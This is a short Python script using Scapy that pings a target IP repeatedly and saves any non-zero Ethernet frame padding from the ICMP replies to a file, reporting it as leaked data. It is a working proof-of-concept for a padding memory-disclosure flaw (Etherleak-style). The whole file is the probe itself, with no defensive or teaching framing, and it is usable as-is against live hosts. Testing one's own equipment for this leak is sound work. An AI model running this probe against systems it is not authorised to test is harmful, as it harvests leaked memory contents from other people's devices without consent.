from scapy.all import srp, Ether, ARP, IP, ICMP, conf
import sys
import struct
from datetime import datetime

IFACE = "eth0"

def collect_padding(target, count, output_file):
    conf.verb = 0

    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target), timeout=2, verbose=0, iface=IFACE)
    if not ans:
        print(f"Could not resolve MAC for {target}")
        sys.exit(1)
    dst_mac = ans[0][1].hwsrc
    print(f"Destination MAC: {dst_mac}")

    pkt = Ether(dst=dst_mac) / IP(dst=target) / ICMP()

    stats = {"total": 0, "non_zero": 0, "bytes_captured": 0}

    print(f"Target: {target}\nStart: {datetime.now().isoformat()}\nCount: {count}\n")

    with open(output_file, "wb") as f:
        for i in range(count):
            ans, _ = srp(pkt, timeout=2, verbose=0, iface=IFACE)
            if not ans:
                continue

            reply = ans[0][1]
            raw = bytes(reply)
            expected_end = 14 + reply[IP].len
            padding = raw[expected_end:]

            if not padding:
                continue

            stats["total"] += 1
            stats["bytes_captured"] += len(padding)

            if any(b != 0 for b in padding):
                stats["non_zero"] += 1
                f.write(struct.pack(">I", i))
                f.write(struct.pack(">H", len(padding)))
                f.write(padding)

                print(f"[{i+1}/{count}] *** NON-ZERO PADDING ({len(padding)}B): {padding.hex()}")
            else:
                print(f"[{i+1}/{count}] zero padding")

    print(f"\n--- Statistics ---")
    print(f"Responses with padding: {stats['total']}")
    print(f"Bytes captured: {stats['bytes_captured']}")
    if stats["total"]:
        ratio = stats["non_zero"] / stats["total"] * 100
        print(f"Leak ratio: {ratio:.1f}%")

    print(f"\nResults saved to: {output_file}")
    print(f"Leak detected: {stats['non_zero']}/{stats['total']} packets ({ratio:.1f}%)" if stats["total"] else "No responses")

if __name__ == "__main__":
    if len(sys.argv) != 4:
        print(f"Usage: sudo python3 {sys.argv[0]} <IP> <num_pings> <output_file>")
        sys.exit(1)

    collect_padding(sys.argv[1], int(sys.argv[2]), sys.argv[3])
